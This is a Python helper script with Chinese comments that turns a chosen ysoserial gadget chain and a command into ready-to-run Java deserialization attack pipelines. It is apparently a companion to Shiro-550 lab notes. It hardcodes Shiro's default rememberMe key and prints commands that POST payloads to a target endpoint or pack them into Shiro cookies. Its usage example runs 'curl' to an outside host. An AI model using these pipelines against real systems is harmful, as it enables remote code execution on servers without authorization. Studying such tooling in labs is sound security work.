#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ysoserial 利用链命令生成器（配套 web/java-gadget.md / web/shiro-550.md）

把"想要执行的命令 + 利用链"翻译成 ysoserial 命令行，以及喂给不同框架的完整管道。
不实际生成序列化数据（那需要 Java + ysoserial.jar），只生成命令，方便理解和复现。

用法：
  python ysoserial_cmd.py --chain CC6 --cmd "calc"
  python ysoserial_cmd.py --chain CommonsBeanutils1 --cmd "curl t.x.cn/1" --shiro-key kPH+bIxk5D2deZiIxcaaaA==
"""
import argparse

CHAINS = {
    "CC1":      "CommonsCollections1  需要 JDK8u72 以前",
    "CC6":      "CommonsCollections6  最稳的 CC 链，不挑 JDK，Shiro 靶场常用",
    "CC7":      "CommonsCollections7  另一条稳链",
    "CommonsBeanutils1": "CB1 链，Shiro 1.2.4 常见（commons-beanutils）",
    "ROME":     "ROME 链，类路径有 rome 时",
    "JDK7u21":  "JDK 原生链，JDK7u21 以前",
    "URLDNS":   "无害探测链，只触发 DNS 请求，用于确认'反序列化可达'",
}

SHIRO_KEY = "kPH+bIxk5D2deZiIxcaaaA=="  # Shiro 官方默认密钥


def main():
    ap = argparse.ArgumentParser(description="ysoserial 命令生成器（仅授权测试）")
    ap.add_argument("--chain", default="CC6", help="利用链名字")
    ap.add_argument("--cmd", default="whoami", help="想执行的命令")
    ap.add_argument("--shiro-key", help="Shiro rememberMe 密钥（base64），给了就输出 Shiro 利用管道")
    ap.add_argument("--list", action="store_true", help="列出常见利用链")
    args = ap.parse_args()

    if args.list:
        print("常见利用链速查：\n")
        for k, v in CHAINS.items():
            print(f"  {k:<20} {v}")
        return

    print(f"[*] 利用链: {args.chain}   命令: {args.cmd}\n")
    print("== 1. 生成序列化 payload ==")
    print(f'  java -jar ysoserial.jar {args.chain} "{args.cmd}" > payload.bin\n')

    print("== 2. 常见投递管道 ==")
    print("  # Shiro rememberMe（配合 shiro_detect.py 爆破出的密钥）：")
    key = args.shiro_key or SHIRO_KEY
    print(f'  java -jar ysoserial.jar {args.chain} "{args.cmd}" | '
          f'python shiro_rememberme_pack.py --key "{key}"   # AES-CBC + Base64')
    print("  # （rememberMe 打包 = Base64( AES-CBC( 序列化字节, 密钥 ) )，")
    print("  #   密钥默认值就是上面这个，550 漏洞的命门）\n")

    print("  # 直接打反序列化接口（POST 二进制）：")
    print(f'  java -jar ysoserial.jar {args.chain} "{args.cmd}" | '
          'curl -X POST --data-binary @- http://target/deserialize\n')

    print("  # URLDNS 无害验证（先确认洞存在再上命令）：")
    print('  java -jar ysoserial.jar URLDNS "http://你的burp-collaborator" > probe.bin\n')

    print("[!] 选链口诀：先 URLDNS 探测可达性 -> 看类路径猜链 -> CC6/CB1 最常用。")
    print("[!] 共同前提：目标有 ysoserial 对应的依赖库版本，否则链子拉不起来。")


if __name__ == "__main__":
    main()
